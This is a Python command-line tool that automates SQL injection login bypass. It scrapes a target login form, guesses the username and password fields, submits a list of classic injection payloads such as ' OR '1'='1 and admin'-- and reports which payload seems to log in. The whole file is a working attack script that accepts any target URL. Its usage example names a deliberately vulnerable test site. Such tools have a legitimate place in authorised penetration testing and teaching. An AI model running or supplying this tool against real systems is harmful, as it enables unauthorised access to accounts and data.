import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin

# A list of common SQL injection payloads for login bypass
PAYLOADS = [
    # Classic OR-based bypasses
    "' OR '1'='1",
    "' OR '1'='1' --",
    "' OR '1'='1' /*",
    "\" OR \"1\"=\"1",
    "\" OR \"1\"=\"1\" --",
    # Comment-based bypasses
    "' OR 'x'='x' --",
    "admin'--",
    "admin' /*",
    # Union-based bypasses (might not work for login but good to have)
    "' UNION SELECT '1','2','3' --",
    # Numeric-based bypasses (if ID is used)
    "1 OR 1=1",
]

def get_form_details(url, session):
    """Extracts form details (action, method, input fields) from a URL."""
    try:
        response = session.get(url)
        soup = BeautifulSoup(response.content, "html.parser")
    except requests.exceptions.RequestException as e:
        print(f"[-] Error fetching URL {url}: {e}")
        return None

    form = soup.find("form")
    if not form:
        print(f"[-] No form found on {url}")
        return None

    details = {"action": form.get("action"), "method": form.get("method", "get").lower()}
    inputs = []
    for input_tag in form.find_all("input"):
        input_type = input_tag.get("type", "text")
        input_name = input_tag.get("name")
        if input_name:
            inputs.append({"type": input_type, "name": input_name})
    
    details["inputs"] = inputs
    return details

def test_sqli_vulnerability(target_url):
    """Tests a target URL for SQL injection vulnerabilities."""
    print(f"[*] Testing {target_url} for SQL injection...")
    
    with requests.Session() as session:
        # Get a session cookie and form details
        form_details = get_form_details(target_url, session)
        if not form_details:
            return

        # Identify username and password fields (common names)
        username_field = None
        password_field = None
        
        for inp in form_details["inputs"]:
            if "user" in inp["name"].lower():
                username_field = inp["name"]
            if "pass" in inp["name"].lower():
                password_field = inp["name"]
        
        # Fallback if not found
        if not username_field or not password_field:
            if len(form_details["inputs"]) >= 2:
                username_field = form_details["inputs"][0]["name"]
                password_field = form_details["inputs"][1]["name"]
            else:
                print("[-] Could not identify username/password fields.")
                return

        print(f"[*] Using fields: Username='{username_field}', Password='{password_field}'")
        
        # Test each payload
        for payload in PAYLOADS:
            print(f"[*] Testing payload: {payload}")
            
            data = {}
            for inp in form_details["inputs"]:
                if inp["name"] == username_field or inp["name"] == password_field:
                    data[inp["name"]] = payload
                else:
                    data[inp["name"]] = "test" # Fill other fields with dummy data

            # Construct the full URL for the form action
            post_url = urljoin(target_url, form_details["action"])

            try:
                if form_details["method"] == "post":
                    res = session.post(post_url, data=data)
                else:
                    res = session.get(post_url, params=data)

                # Check for common login success indicators
                if check_login_success(res):
                    print("\n[!!!] POTENTIAL VULNERABILITY FOUND!")
                    print(f"[!!!] Payload '{payload}' might have bypassed the login.")
                    print(f"[!!!] Check the response content or visit the target URL manually.")
                    print(f"[!!!] Response Status Code: {res.status_code}")
                    # You might want to print part of the response to verify
                    # print(res.text[:500]) 
                    return True # Stop after finding the first working payload
            except requests.exceptions.RequestException as e:
                print(f"[-] Error during request with payload '{payload}': {e}")
        
        print("\n[-] No obvious vulnerabilities found with the tested payloads.")
        return False

def check_login_success(response):
    """A simple heuristic to check if login was successful."""
    success_indicators = ["dashboard", "welcome", "logout", "admin panel", "profile"]
    failure_indicators = ["error", "invalid", "incorrect", "failed", "denied"]
    
    response_text = response.text.lower()
    
    # Check for failure indicators first
    for indicator in failure_indicators:
        if indicator in response_text:
            return False
            
    # Check for success indicators
    for indicator in success_indicators:
        if indicator in response_text:
            return True
            
    # If status code is a redirect (3xx), it might be a successful login
    if response.status_code >= 300 and response.status_code < 400:
        return True
        
    return False

if __name__ == "__main__":
    import sys
    if len(sys.argv) != 2:
        print("Usage: python sqli_tool.py <target_login_url>")
        print("Example: python sqli_tool.py http://testphp.vulnweb.com/login.php")
        sys.exit(1)
        
    target_url = sys.argv[1]
    test_sqli_vulnerability(target_url)